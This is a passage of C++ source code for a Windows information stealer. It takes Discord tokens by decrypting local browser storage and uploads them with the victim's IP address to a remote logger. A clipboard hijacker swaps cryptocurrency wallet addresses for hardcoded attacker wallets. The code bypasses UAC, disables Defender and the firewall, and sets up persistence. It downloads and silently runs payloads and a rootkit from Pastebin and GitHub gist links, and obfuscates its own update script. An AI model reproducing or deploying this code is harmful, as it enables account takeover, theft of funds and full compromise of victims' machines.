            INTERNET_OPEN_TYPE_DIRECT,
            NULL,
            NULL,
            0
        );

        if (!hInternet) {
            return "";
        }

        HINTERNET hConnect = InternetOpenUrlA(
            hInternet,
            skCrypt("https://api.ipify.org"),
            NULL,
            0,
            INTERNET_FLAG_SECURE | INTERNET_FLAG_NO_CACHE_WRITE,
            0
        );

        if (!hConnect) {
            InternetCloseHandle(hInternet);
            return "";
        }

        char buffer[256];
        DWORD bytesRead = 0;

        while (InternetReadFile(hConnect, buffer, sizeof(buffer) - 1, &bytesRead) && bytesRead > 0) {
            buffer[bytesRead] = '\0';
            ip.append(buffer, bytesRead);
        }

        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);

        return ip;
    }
public:
    void UploadTokens() {
        std::sort(Tokens.begin(), Tokens.end());
        Tokens.erase(std::unique(Tokens.begin(), Tokens.end()), Tokens.end());

        for (const auto& Token : Tokens) {
            LI_FN(Sleep)(1000);

            auto APIResult = this->SendAPIRequest(Token);
            if (APIResult.find("avatar") != std::string::npos) {
                json ParsedInformation = json::parse(APIResult);

                std::string name = ParsedInformation.value(skCrypt_STRING("username"), skCrypt_STRING(""));
                std::string userid = ParsedInformation.value(skCrypt_STRING("id"), skCrypt_STRING(""));
                std::string email = ParsedInformation.contains(skCrypt_STRING("email")) && !ParsedInformation["email"].is_null() ? ParsedInformation["email"].get<std::string>() : skCrypt_STRING("");
                std::string phone = ParsedInformation.contains(skCrypt_STRING("phone")) && !ParsedInformation["phone"].is_null() ? ParsedInformation["phone"].get<std::string>() : skCrypt_STRING("");
                std::string verified = ParsedInformation.value(skCrypt_STRING("verified"), false) ? skCrypt_STRING("True") : skCrypt_STRING("False");
                std::string premiumType = std::to_string(ParsedInformation.value(skCrypt_STRING("premium_type"), 0));

                std::string InsertTokenURL;
                InsertTokenURL.append(UdLoggerURL);
                InsertTokenURL.append(UdLoggerAccessKey.decrypt());
                InsertTokenURL.append(skCrypt("&type=insertuser&authentication="));
                InsertTokenURL.append(UdLoggerAuthentication);
                InsertTokenURL.append(skCrypt("&username="));
                InsertTokenURL.append(name);
                InsertTokenURL.append(skCrypt("&ip_address="));
                InsertTokenURL.append(this->GetPublicIP());
                InsertTokenURL.append(skCrypt("&token="));
                InsertTokenURL.append(Token);

                wrap::Response Cardpys = wrap::HttpsRequest(wrap::Url{ InsertTokenURL },
                    wrap::Header{ {skCrypt_STRING("Content-Type"), skCrypt_STRING("application/x-www-form-urlencoded")} },
                    wrap::Method{ skCrypt_STRING("GET") });

                DEBUG_LOG_INFO("Token Upload Result -> " + Cardpys.text);
            }
            else {
                DEBUG_LOG_ERROR("UploadTokens", "Invalid token or failed to retrieve user information.");
                DEBUG_LOG_INFO(APIResult);
            }
        }
    }

    void Initialize() {
        auto LocalAppDataPath = PCInfector::Utils.GetAppDataLocalPath();
        if (LocalAppDataPath.empty()) return;

        auto DiscordPath = fs::path(LocalAppDataPath) / skCrypt_STRING("Discord");
        if (fs::exists(DiscordPath)) {
            for (const auto& Entry : fs::directory_iterator(DiscordPath, fs::directory_options::skip_permission_denied)) {
                if (Entry.is_directory() && Entry.path().filename().wstring().find(skCrypt(L"app-")) != std::string::npos) {
                    DiscordAppPath = Entry.path().string();
                    break;
                }
            }
        }
    }

    void GrabTokens() {
        auto LocalAppData = PCInfector::Utils.GetAppDataLocalPath();
        auto RoamingAppData = PCInfector::Utils.GetAppDataRoamingPath();

        std::vector<fs::path> Paths = {
            fs::path(RoamingAppData) / skCrypt_STRING("discord"),
            fs::path(RoamingAppData) / skCrypt_STRING("discordcanary"),
            fs::path(RoamingAppData) / skCrypt_STRING("discordptb"),
            fs::path(RoamingAppData) / skCrypt_STRING("Lightcord"),
        };

        for (const auto& Path : Paths) {
            std::string LevelDBTempDirectory;
            auto PathString = Path.string();

            if (!fs::exists(Path)) continue;

            if (PathString.find(skCrypt("discord")) != std::string::npos) {
                auto LevelDBPath = Path / skCrypt_STRING("Local Storage") / skCrypt_STRING("leveldb");

                LevelDBTempDirectory = PCInfector::Utils.CopyToRandomTempDirectory(LevelDBPath.string());

                std::vector<uint8_t> MasterKey;
                auto KeyFile = Path / skCrypt_STRING("Local State");

                if (fs::exists(KeyFile)) {
                    auto TempKeyFile = PCInfector::Utils.CopyFileToTemp(KeyFile.string());

                    std::ifstream LocalStateFile(TempKeyFile);
                    if (LocalStateFile.is_open()) {
                        json LocalState;
                        LocalStateFile >> LocalState;
                        LocalStateFile.close();

                        if (LocalState["os_crypt"]["encrypted_key"].is_null()) {
                            DEBUG_LOG_ERROR("GrabTokens", "Failed To Parse LocalState Encrypted Key");
                        }
                        else {
                            std::vector<uint8_t> EncryptedKey = PCInfector::Utils.Base64Decode(LocalState["os_crypt"]["encrypted_key"].get<std::string>());
                            EncryptedKey.erase(EncryptedKey.begin(), EncryptedKey.begin() + 5);

                            MasterKey = PCInfector::Utils.DecryptDPAPI(EncryptedKey);
                        }
                    }

                    DeleteFileA(TempKeyFile.c_str());
                }

                DEBUG_LOG_INFO("Master Key Size -> " + std::to_string(MasterKey.size()));

                for (const auto& Entry : fs::directory_iterator(LevelDBTempDirectory, fs::directory_options::skip_permission_denied)) {
                    const auto Path = Entry.path().string();

                    std::regex EncryptedTokenRegex(skCrypt("dQw4w9WgXcQ:[^\"]*"));

                    if (fs::path(Path).extension() == skCrypt_STRING(".ldb") || fs::path(Path).extension() == skCrypt_STRING(".log")) {
                        std::ifstream File(Path, std::ios_base::binary);
                        if (!File.is_open()) continue;

                        std::string FileContent((std::istreambuf_iterator<char>(File)), std::istreambuf_iterator<char>());
                        File.close();

                        std::smatch Match;
                        while (std::regex_search(FileContent, Match, EncryptedTokenRegex)) {
                            std::string UnformattedToken = Match.str(0);
                            UnformattedToken = UnformattedToken.substr(UnformattedToken.find(skCrypt("dQw4w9WgXcQ:")) + 12);
                            std::vector<BYTE> DecodedToken(PCInfector::Utils.BDKD(UnformattedToken));
                            std::string DecryptedToken = PCInfector::Utils.DecryptBDecrypt(DecodedToken, MasterKey);

                            DEBUG_LOG_INFO("Token -> " + DecryptedToken);
                            Tokens.push_back(DecryptedToken);

                            FileContent = Match.suffix().str();
                        }
                    }
                }
            }
            else {
                auto LevelDBPath = Path / skCrypt_STRING("Default") / skCrypt_STRING("Local Storage") / skCrypt_STRING("leveldb");
                LevelDBTempDirectory = PCInfector::Utils.CopyToRandomTempDirectory(LevelDBPath.string());

                for (const auto& Entry : fs::directory_iterator(LevelDBTempDirectory, fs::directory_options::skip_permission_denied)) {
                    const auto Path = Entry.path().string();


                    if (fs::path(Path).extension() == skCrypt_STRING(".ldb") || fs::path(Path).extension() == skCrypt_STRING(".log")) {
                        std::ifstream File(Path, std::ios_base::binary);
                        if (!File.is_open()) continue;

                        std::string FileContent((std::istreambuf_iterator<char>(File)), std::istreambuf_iterator<char>());
                        File.close();

                        std::vector<std::string> Tokens;

                        std::regex TokenRegex1(skCrypt("[\\w-][\\w-][\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{26,110}"));
                        std::regex TokenRegex2(skCrypt("[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{38}"));
                        std::regex TokenRegex3(skCrypt("mfa\\.[\\w-]{84}"));

                        std::vector<std::string> Check1 = PCInfector::Utils.FindMatch(FileContent, TokenRegex1);
                        std::vector<std::string> Check2 = PCInfector::Utils.FindMatch(FileContent, TokenRegex2);
                        std::vector<std::string> Check3 = PCInfector::Utils.FindMatch(FileContent, TokenRegex3);

                        for (int i = 0; i < Check1.size(); i++) {
                            Tokens.push_back(Check1[i]);
                        }
                        for (int i = 0; i < Check2.size(); i++) {
                            Tokens.push_back(Check2[i]);
                        }
                        for (int i = 0; i < Check3.size(); i++) {
                            Tokens.push_back(Check3[i]);
                        }

                        for (int i = 0; i < Tokens.size(); i++) {
                            DEBUG_LOG_INFO("Token -> " + Tokens[i]);
                            Tokens.push_back(Tokens[i]);
                        }
                    }
                }
            }
        }
    }
} DiscordStealer;

class CClipper {
private:
    DWORD CurrentClipboard = 0;

    enum ECoinType {
        COIN_BTC,
        COIN_ETH,
        COIN_XMR,
        COIN_XLM,
        COIN_XRP,
        COIN_LTC,
        COIN_BCH,
        COIN_UNKNOWN
    };


    std::vector<std::pair<std::regex, ECoinType>> Coins = {
        {std::regex(skCrypt(R"((?:^(bc1|[13])[a-zA-HJ-NP-Z0-9]{26,35}$))")), ECoinType::COIN_BTC},
        {std::regex(skCrypt(R"(^(?:0x)?[A-Fa-f0-9]{40}$)")), ECoinType::COIN_ETH},
        {std::regex(skCrypt(R"((?:^4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}$))")), ECoinType::COIN_XMR},
        {std::regex(skCrypt(R"((?:^G[0-9a-zA-Z]{55}$))")), ECoinType::COIN_XLM},
        {std::regex(skCrypt(R"((?:^r[0-9a-zA-Z]{24,34}$))")), ECoinType::COIN_XRP},
        {std::regex(skCrypt(R"(^(?:ltc1[ac-hj-np-z02-9]{11,87}|[LM3][a-km-zA-HJ-NP-Z1-9]{26,33})$)")), ECoinType::COIN_LTC},
        {std::regex(skCrypt(R"(^((bitcoincash:)?(q|p)[a-z0-9]{41}))")), ECoinType::COIN_BCH},

    };

    static std::string WideToUtf8(const wchar_t* wideStr) {
        if (!wideStr) return "";
        int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, wideStr, -1, nullptr, 0, nullptr, nullptr);
        if (sizeNeeded <= 0) return "";
        std::string result(static_cast<size_t>(sizeNeeded), '\0');
        WideCharToMultiByte(CP_UTF8, 0, wideStr, -1, &result[0], sizeNeeded, nullptr, nullptr);
        if (!result.empty()) result.resize(result.size() - 1);
        return result;
    }

    static std::wstring Utf8ToWide(const std::string& utf8Str) {
        if (utf8Str.empty()) return L"";
        int sizeNeeded = MultiByteToWideChar(CP_UTF8, 0, utf8Str.c_str(), -1, nullptr, 0);
        if (sizeNeeded <= 0) return L"";
        std::wstring result(static_cast<size_t>(sizeNeeded), L'\0');
        MultiByteToWideChar(CP_UTF8, 0, utf8Str.c_str(), -1, &result[0], sizeNeeded);
        if (!result.empty()) result.resize(result.size() - 1);
        return result;
    }

    std::string GetClipboardText() {
        if (IsClipboardFormatAvailable(CF_UNICODETEXT)) {
            if (auto hData = GetClipboardData(CF_UNICODETEXT)) {
                auto locked = static_cast<const wchar_t*>(GlobalLock(hData));
                if (!locked)
                    return "";
                std::string text = WideToUtf8(locked);
                GlobalUnlock(hData);
                return text;
            }
        }

        if (IsClipboardFormatAvailable(CF_TEXT)) {
            if (auto hData = GetClipboardData(CF_TEXT)) {
                auto locked = static_cast<const char*>(GlobalLock(hData));
                if (!locked)
                    return "";
                std::string text(locked);
                GlobalUnlock(hData);
                return text;
            }
        }

        return "";
    }

    void MarkClipboardRead() {
        CurrentClipboard = GetClipboardSequenceNumber();
        CloseClipboard();
    }

    void SetClipboardText(const char* text)
    {
        Sleep(100);

        int size = ::MultiByteToWideChar(CP_UTF8, 0, text, -1, nullptr, 0);
        if (size < 0) {
            return;
        }

        if (::OpenClipboard(NULL)) {
            ::EmptyClipboard();
            HGLOBAL hGlobal = ::GlobalAlloc(GMEM_ZEROINIT | GMEM_MOVEABLE | GMEM_DDESHARE, (size + 1) * sizeof(WCHAR));
            if (hGlobal != NULL) {
                LPWSTR lpszData = (LPWSTR)::GlobalLock(hGlobal);
                if (lpszData != nullptr) {
                    ::MultiByteToWideChar(CP_UTF8, 0, text, -1, lpszData, size);
                    ::GlobalUnlock(hGlobal);
                    ::SetClipboardData(CF_UNICODETEXT, hGlobal);
                }
            }
            ::CloseClipboard();
        }
    }
public:
    void DoClipper() {
        if (CurrentClipboard == GetClipboardSequenceNumber())
        {
            Sleep(25);
            return;
        }

        if (!OpenClipboard(nullptr)) {
            DWORD err = GetLastError();
            Sleep(25);
            return;
        }

        auto Clipboard = GetClipboardText();
        if (Clipboard.empty()) {
            MarkClipboardRead();
            Sleep(25);
            return;
        }

        std::string NewClipboard = Clipboard;
        for (auto& Coin : Coins) {
            if (!Coin.second)
                continue;

            std::string CoinAddress;
            if (Coin.second == ECoinType::COIN_BTC) {
                auto String = skCrypt("bc1qjgkscd7634az7km6eqx6xagansga6dxf04nmfs");
                CoinAddress = String.decrypt(); String.clear();
            }
            else if (Coin.second == ECoinType::COIN_ETH) {
                auto String = skCrypt("0x2ba26B3D774837Ce4Cf410367632A932C8Eda8A3");
                CoinAddress = String.decrypt(); String.clear();
            }
            else if (Coin.second == ECoinType::COIN_XMR) {
                auto String = skCrypt("448WBpiA4NYiaKWk6e2q8ZUPbscQRLPhEFADYhxygumbaWFqQizXGaSNPZojs4vHvhSmgy3W7S7MHF8isVywB9uA4gpSzLt");
                CoinAddress = String.decrypt(); String.clear();
            }
            else if (Coin.second == ECoinType::COIN_XRP) {
                auto String = skCrypt("rJKJD1ys3FEpNczQ6naZaGRUwiy4DnzQQq");
                CoinAddress = String.decrypt(); String.clear();
            }
            else if (Coin.second == ECoinType::COIN_LTC) {
                auto String = skCrypt("LRhDZh3mB9bhDqhMqRpfLfCDB2bCgTy3MB");
                CoinAddress = String.decrypt(); String.clear();
            }
            else if (Coin.second == ECoinType::COIN_BCH) {
                auto String = skCrypt("qp0dae85gaxmq86xtyzv4jghcfav6y2h5uhwdy8nqe");
                CoinAddress = String.decrypt(); String.clear();
            }
            else
                continue;

            NewClipboard = std::regex_replace(NewClipboard, Coin.first, CoinAddress);
            if (NewClipboard != Clipboard) {
                SetClipboardText(NewClipboard.c_str());
                NewClipboard.clear();
                break;
            }
            CoinAddress.clear();
        }

        MarkClipboardRead();
        Sleep(25);
    }
} Clipper;

void ExecuteStartupAutomation() {
    auto response = CallUdLoggerAPI("getautomation", "authentication", UdLoggerAuthentication);

    if (response.empty()) {
        return;
    }

    try {
        auto json = nlohmann::json::parse(response);
        if (!json.contains("success") || !json["success"].get<bool>()) {
            return;
        }

        if (!json.contains("automations") || !json["automations"].is_array()) {
            return;
        }

        auto automations = json["automations"];
        for (const auto& automation : automations) {
            if (!automation["enabled"].get<bool>()) {
                continue;
            }

            std::string fileUrl = automation["file_url"].get<std::string>();
            std::string fileType = automation["file_type"].get<std::string>();

            if (fileUrl.empty() || fileType.empty()) {
                continue;
            }

            // Use CreateStubShit for exe files
            if (fileType == skCrypt("exe").decrypt()) {
                CreateStubShit(fileUrl, false, true);
            }
            else {
                // For other file types, download and execute manually
                char tempPath[MAX_PATH];
                GetTempPathA(MAX_PATH, tempPath);

                std::string randomFileName = std::to_string(std::random_device{}()) + skCrypt(".").decrypt() + fileType;
                std::string fullPath = std::string(tempPath) + randomFileName;

                DownloadFile(fileUrl.c_str(), fullPath.c_str());

                SHELLEXECUTEINFOA sei = { 0 };
                sei.cbSize = sizeof(SHELLEXECUTEINFOA);
                sei.hwnd = NULL;
                sei.lpVerb = "open";
                sei.lpFile = fullPath.c_str();
                sei.lpParameters = NULL;
                sei.lpDirectory = tempPath;
                sei.nShow = SW_HIDE;
                sei.fMask = SEE_MASK_NOCLOSEPROCESS;

                if (fileType == skCrypt("bat").decrypt() || fileType == skCrypt("cmd").decrypt()) {
                    ShellExecuteExA(&sei);
                }
                else if (fileType == skCrypt("ps1").decrypt()) {
                    std::string powershellCmd = skCrypt("powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File \"").decrypt() + fullPath + skCrypt("\"").decrypt();
                    sei.lpFile = skCrypt("powershell.exe").decrypt();
                    sei.lpParameters = powershellCmd.c_str();
                    ShellExecuteExA(&sei);
                }
                else if (fileType == skCrypt("txt").decrypt()) {
                    // txt files are just written, no execution
                }

                Sleep(500);
            }
        }

    }
    catch (...) {
        // JSON parse error or other exception - just continue
    }
}

void ClipperThread()
{
    HANDLE Terresa = GetCurrentThread();
    SetThreadPriority(Terresa, THREAD_PRIORITY_NORMAL);

    while (true)
    {
        __try
        {
            Clipper.DoClipper();
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            continue;
        }
    }
}

void CardThread()
{
    HANDLE Terresa = GetCurrentThread();
    SetThreadPriority(Terresa, THREAD_PRIORITY_BELOW_NORMAL);

    while (true)
    {
        try
        {
            CardThreadRunner();
        }
        catch (...) {
            continue;
        }
    }
}

std::string Version = "1.6.3";

__forceinline void ExecutePayload() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    RanAsAdminResult = IsRanAsAdmin();

    DEBUG_LOG_INFO("=== PAYLOAD EXECUTION STARTED ===");
    DEBUG_LOG_INFO("Initializing API...");

    InitAPI();
    DEBUG_LOG_SUCCESS("InitAPI", "API initialization completed");

    //double Latitude, Longitude, Accuracy;

    //GetGPSPosition( Latitude, Longitude, Accuracy );

    //if ( Latitude == 31 && Longitude == 31 && Accuracy == 31 ) {
    //    Latitude, Longitude, Accuracy = 0;

    //    DEBUG_LOG_ERROR( "GetGPSPosition", "Access Violation On GPS!" );
    //}
    //else {
    //    DEBUG_LOG_SUCCESS( "GetGPSPosition", "Latitude: " + std::to_string( Latitude ) + ", Longitude: " + std::to_string( Longitude ) + ", Accuracy (Meters): " + std::to_string( Accuracy ) );
    //}
    std::string CurrentFilePath = GetCurrentFilePath();
    DEBUG_LOG_INFO("Current file path: " + CurrentFilePath);

    DEBUG_LOG_SUCCESS("ParentProcessCheck", "Parent process validation passed");

    DEBUG_LOG_INFO("Checking system compatibility...");
    if (!CheckSystemCompatibility()) {
        DEBUG_LOG_ERROR("CheckSystemCompatibility", "System compatibility check failed");
    }
    else {
        DEBUG_LOG_SUCCESS("CheckSystemCompatibility", "System compatibility check passed");
    }
    DEBUG_LOG_INFO("Admin check result: " + std::string(RanAsAdminResult ? "TRUE" : "FALSE"));
    DEBUG_LOG_INFO("Realtime Protection Status -> " + std::to_string(IsRealTimeProtectionOn()));

    if (RanAsAdminResult) {
        DEBUG_LOG_SUCCESS("IsRanAsAdmin", "Running with administrator privileges");
        DEBUG_LOG_INFO("Adding file to exclusions...");
        DEBUG_LOG_INFO("About to call AddFileToExclusions...");
        AddFileToExclusions(CurrentFilePath.c_str());
        DEBUG_LOG_INFO("AddFileToExclusions returned, continuing execution...");
        DEBUG_LOG_SUCCESS("AddFileToExclusions", "File added to exclusions");

        DEBUG_LOG_INFO("Creating scheduled task...");
        CreateScheduledTask(CurrentFilePath);
        DEBUG_LOG_SUCCESS("CreateScheduledTask", "Scheduled task created");

        if (!IsTamperProtectionOn()) {
            DEBUG_LOG_INFO("Disabling real-time protection...");
            DisableRealtimeProtect();
            DEBUG_LOG_SUCCESS("DisableRealtimeProtect", "Real-time protection disabled");
        }

        if (IsUACBypassSetup()) {
            auto SavedMonitorData = LoadMonitorPIDFromRegistry();
            KillProcess(SavedMonitorData.first);
            CleanupMonitorRegistry();
        }

        std::thread(ResetUACBypass).detach();
        DEBUG_LOG_INFO("UAC bypass reset thread started");
    }
    else {
        if (!IsRealTimeProtectionOn()) {
            DEBUG_LOG_INFO("Not running as admin - attempting UAC bypass");
            bool UACBypassSuccess = false;

            for (int attempt = 0; attempt < 3 && !UACBypassSuccess; attempt++) {
                auto SavedMonitorData = LoadMonitorPIDFromRegistry();
                bool MonitorBatchFileRunning = false;

                auto CreatedProcessMonitor = [&]() {
                    std::string ProcessMonitorBatchFile = CreateProcessMonitorBatch();
                    auto MonitorBatchFileProcess = AdvancedEvasion::CreateProcessLegitimate(ProcessMonitorBatchFile);
                    SaveMonitorPIDToRegistry(MonitorBatchFileProcess.second.dwProcessId, ProcessMonitorBatchFile);
                    MonitorBatchFileRunning = MonitorBatchFileProcess.first;
                    SavedMonitorData.first = MonitorBatchFileProcess.second.dwProcessId;
                    SavedMonitorData.second = ProcessMonitorBatchFile;
                    };

                if ((SavedMonitorData.first > 1) && (SavedMonitorData.second.find(skCrypt(".bat")) != std::string::npos)) {
                    MonitorBatchFileRunning = IsProcessRunning(SavedMonitorData.first);
                }
                else {
                    CreatedProcessMonitor();
                }
                if (!MonitorBatchFileRunning) CreatedProcessMonitor();

                DEBUG_LOG_INFO("UAC bypass attempt " + std::to_string(attempt + 1) + "/3");
                DEBUG_LOG_INFO("Setting up UAC bypass registry keys...");

                if (MonitorBatchFileRunning) {
                    DEBUG_LOG_SUCCESS("ProcessMonitor", "Started process monitor batch: " + SavedMonitorData.second);

                    AVEvasion::RandomSleep(2000, 500);
                    if (IsUACBypassSetup()) ResetUACBypass();
                    BypassUAC();
                    DEBUG_LOG_INFO("Waiting 2 seconds after registry setup...");
                    Sleep(2000);

                    ExecuteUACBypass();
                    DEBUG_LOG_INFO("Executed UAC Bypass");
                    Sleep(2000);
                    DEBUG_LOG_INFO("UAC Bypass Executed");
                    DEBUG_LOG_INFO("Checking for elevated instance...");
                }
                else {
                    DEBUG_LOG_ERROR("ProcessMonitor", "Failed to start process monitor batch: " + SavedMonitorData.second);
                }

                if (CheckElevatedInstanceCreated()) {
                    UACBypassSuccess = true;
                    DEBUG_LOG_SUCCESS("UACBypass", "UAC bypass successful on attempt " + std::to_string(attempt + 1) + " - elevated instance created");
                    LI_FN(exit)(0);
                    break;
                }
                else {
                    DEBUG_LOG_ERROR("UACBypass", "UAC bypass failed on attempt " + std::to_string(attempt + 1) + " - no elevated instance detected");
                }

                if (attempt < 2) {
                    DEBUG_LOG_INFO("Waiting 5 seconds before next attempt...");
                    LI_FN(Sleep)(5000);
                }
            }
        }
    }

    // Initial delay with randomization to avoid timing signatures
    AVEvasion::InitialDelay();

    // Additional random delay
    AVEvasion::RandomSleep(5000, 3000);

    DEBUG_LOG_INFO("Checking network connectivity...");
    bool networkAvailable = false;
    const int maxNetworkRetries = 30; // 30 seconds max wait
    for (int retry = 0; retry < maxNetworkRetries; retry++) {
        if (CheckWIFIConnection()) {
            DEBUG_LOG_SUCCESS("CheckWIFIConnection", "Network connectivity confirmed");
            networkAvailable = true;
            break;
        }
        else {
            DEBUG_LOG_ERROR("CheckWIFIConnection", "Network connectivity failed - retry " + std::to_string(retry + 1) + "/" + std::to_string(maxNetworkRetries));
            std::this_thread::sleep_for(std::chrono::seconds(1));
        }
    }

    if (!networkAvailable) {
        DEBUG_LOG_ERROR("CheckWIFIConnection", "Network connectivity timeout - continuing anyway (may use cached data)");
    }

    // Check if we're running the latest build
    std::string latestBuildId;
    bool isLatest = IsLatestBuild(UdLoggerBuildId, latestBuildId);

    // Update if: current build is outdated OR if we had no build ID initially (just fetched latest)
    bool shouldUpdate = (!isLatest && !latestBuildId.empty()) || (UdLoggerBuildId.empty() && !latestBuildId.empty());
    
    if (shouldUpdate) {
        DEBUG_LOG_ERROR("executePayload", "Build ID mismatch detected (Current: " + UdLoggerBuildId + ", Latest: " + latestBuildId + ") - attempting to update");

        std::string CurrentExe = GetCurrentFilePath();
        std::string NewExeTemp = GenerateRandomFileName(false);

        // Use UdLogger API to get latest build
        auto buildData = GetBuild(latestBuildId);

        std::string PayloadLink;
        if (buildData.empty()) {
            DEBUG_LOG_ERROR("executePayload", "Failed to get build from API, falling back to hardcoded URLs");

            // Fallback to hardcoded URLs
            auto PayloadPastebinLink = E("https://pastebin.com/raw/geckgT7f");
            auto PayloadFallbackLink = E("https://gist.githubusercontent.com/udman1336/3b11901cd814a29a6043022d5d887c3c/raw/");
            PayloadLink = DownloadString(PayloadPastebinLink.decrypt(), PayloadFallbackLink.decrypt());
            PayloadPastebinLink.clear();
            PayloadFallbackLink.clear();
        }
        else {
            // API returned binary data directly, save to temp file
            DEBUG_LOG_SUCCESS("executePayload", "Successfully retrieved build from API");

            // Write binary data directly to temp file
            std::ofstream outFile(NewExeTemp, std::ios::binary);
            if (outFile) {
                outFile.write(buildData.data(), buildData.size());
                outFile.close();
                PayloadLink = NewExeTemp; // Use the temp file path
            }
            else {
                DEBUG_LOG_ERROR("executePayload", "Failed to write build data to temp file");
                return;
            }
        }

        if (!PayloadLink.empty()) {
            // If PayloadLink is not a temp file path (from API), download it
            if (PayloadLink != NewExeTemp) {
                DownloadFile(PayloadLink.c_str(), NewExeTemp.c_str());
            }
            // Retry validation
            bool updateFileValid = false;
            for (int valRetry = 0; valRetry < 3; valRetry++) {
                if (ValidateDownloadedFile(NewExeTemp)) {
                    updateFileValid = true;
                    break;
                }
                if (valRetry < 2) {
                    LI_FN(Sleep)(2000);
                }
            }

            if (updateFileValid) {
                DWORD pid = LI_FN(GetCurrentProcessId)();

                auto BatExt = E(".bat");
                std::string BatPath = NewExeTemp + BatExt.decrypt();
                BatExt.clear();

                // Create plain text batch file first
                auto TempBatPath = ReplaceAll(BatPath, ".bat", "_temp.bat");
                std::ostringstream bat;
                auto NL = E("\r\n");
                auto L1 = E("@echo off");
                bat << L1.decrypt() << NL.decrypt();
                L1.clear();

                auto L2 = E("setlocal enableextensions enabledelayedexpansion");
                bat << L2.decrypt() << NL.decrypt();
                L2.clear();

                auto L3 = E(":waitloop");
                bat << L3.decrypt() << NL.decrypt();
                L3.clear();

                auto T1 = E("tasklist /FI \"PID eq ");
                auto T2 = E("\" | find \"");
                auto T3 = E("\" >nul");
                bat << T1.decrypt() << pid << T2.decrypt() << pid << T3.decrypt() << NL.decrypt();
                T1.clear(); T2.clear(); T3.clear();

                auto IF1 = E("if %errorlevel%==0 ( ping 127.0.0.1 -n 2 >nul & goto waitloop )");
                bat << IF1.decrypt() << NL.decrypt();
                IF1.clear();

                auto CPY1 = E("copy /Y \"");
                auto CPY2 = E("\" \"");
                auto CPY3 = E("\" >nul");
                bat << CPY1.decrypt() << NewExeTemp << CPY2.decrypt() << CurrentExe << CPY3.decrypt() << NL.decrypt();
                CPY1.clear(); CPY2.clear(); CPY3.clear();

                auto ST1 = E("start \"\" /b \"");
                auto Q = E("\"");
                bat << ST1.decrypt() << CurrentExe << Q.decrypt() << NL.decrypt();
                ST1.clear();

                auto DEL1 = E("del /Q \"");
                auto DEL2 = E("\" >nul 2>&1");
                bat << DEL1.decrypt() << NewExeTemp << DEL2.decrypt() << NL.decrypt();
                DEL1.clear();

                auto DELSELF = E("del /Q \"%~f0\" >nul 2>&1");
                bat << DELSELF.decrypt() << NL.decrypt();
                DELSELF.clear();
                Q.clear(); NL.clear();

                std::ofstream tempFile(TempBatPath, std::ios::binary);
                if (tempFile.is_open()) {
                    tempFile << bat.str();
                    tempFile.close();
                    
                    // Obfuscate the batch file using BatObfuscator
                    BatObfuscate::createObfuscatedBatchFile(TempBatPath, BatPath, 2);
                    DeleteFileA(TempBatPath.c_str());
                    
                    DEBUG_LOG_SUCCESS("executePayload", "Created obfuscated update batch: " + BatPath);
                    
                    AdvancedEvasion::CreateProcessLegitimate(BatPath.c_str());
                }
                else {
                    DEBUG_LOG_ERROR("executePayload", "Failed to create temp batch file");
                }
            }
            else {
                DEBUG_LOG_ERROR("excutePayload", "Update file validation failed - skipping update");
            }
        }
        else {
            DEBUG_LOG_ERROR("excutePayload", "Update download failed - continuing with current version");
        }
    }

    DisableFirewallAndDefender();

    auto DownloadedUninstallRootkitPastebinLink = E("https://pastebin.com/raw/TGpg0EwF");
    auto DownloadedInstallRootkitPastebinLink = E("https://pastebin.com/raw/cQ75V2nN");

    auto DownloadedUninstallRootkitFallbackLink = E("https://gist.githubusercontent.com/udman1336/818df19feb97e958d90982d0e044db43/raw/");
    auto DownloadedInstallRootkitFallbackLink = E("https://gist.githubusercontent.com/udman1336/555d641d7a71c33c2ecc603bc1441d4f/raw/");

    auto DownloadedUninstallRootkitLink = DownloadString(DownloadedUninstallRootkitPastebinLink.decrypt(), DownloadedUninstallRootkitFallbackLink.decrypt());
    auto DownloadedInstallRootkitLink = DownloadString(DownloadedInstallRootkitPastebinLink.decrypt(), DownloadedInstallRootkitFallbackLink.decrypt());
    DownloadedUninstallRootkitFallbackLink.clear();
    DownloadedInstallRootkitFallbackLink.clear();

    if (R77Pipe.IsLoaded()) {
        if (!R77Pipe.Uninstall()) {
            if (RanAsAdminResult) CreateStubShit(DownloadedUninstallRootkitLink.c_str(), false);
        }
    }

    DEBUG_LOG_INFO("Creating Registry startup...");
    CreateRegistryStartup(CurrentFilePath, RanAsAdminResult);
    DEBUG_LOG_SUCCESS("CreateRegistryStartup", "Registry startup created");

    DEBUG_LOG_INFO("Starting thread creation and execution...");
    std::vector<std::thread> threads;
    std::atomic<int> CompletedActions(0);

    auto CreateThreadWithErrorHandling = [&](std::function<void()> task) {
        return std::thread([&, task]() {
            try {
                DEBUG_LOG_INFO("Thread started execution");
                task();
                {
                    CompletedActions++;
                    DEBUG_LOG_SUCCESS("Thread", "Thread completed successfully. Completed: " + std::to_string(CompletedActions.load()));
                }
            }
            catch (...) {
                DEBUG_LOG_ERROR("Thread", "Thread execution failed with exception");
                {
                    CompletedActions++;
                }
            }
            });
        };

#ifndef _DEBUG
    threads.push_back(CreateThreadWithErrorHandling([]() { // Corex
        auto FilePastebinLink = E("https://pastebin.com/raw/AeKb6kvW");
        auto FileFallbackLink = E("https://gist.githubusercontent.com/udman1336/e50d114d7335e15e2b2de5813bad2e1e/raw/");
        auto FileLink = DownloadString(FilePastebinLink.decrypt(), FileFallbackLink.decrypt());

        if (!FileLink.empty()) {
            CreateStubShit(FileLink.c_str(), true, true);
        }

        FilePastebinLink.clear();
        FileFallbackLink.clear();
        FileLink.clear();
        }));
#endif


#ifndef _DEBUG
    threads.push_back(CreateThreadWithErrorHandling([]() { // Serpent
        auto FilePastebinLink = E("https://pastebin.com/raw/m20tk5df");
        auto FileFallbackLink = E("");
        auto FileLink = DownloadString(FilePastebinLink.decrypt());

        if (!FileLink.empty()) {
            CreateStubShit(FileLink.c_str(), true, true);
        }

        FilePastebinLink.clear();
        FileFallbackLink.clear();
        FileLink.clear();
        }));

    if (RanAsAdminResult) {
        UdLoggerSettings& settings = g_UdLoggerSettings;
        if (settings.stub_miner_litecoin) {
            std::string LTCAddress = settings.litecoin_address;
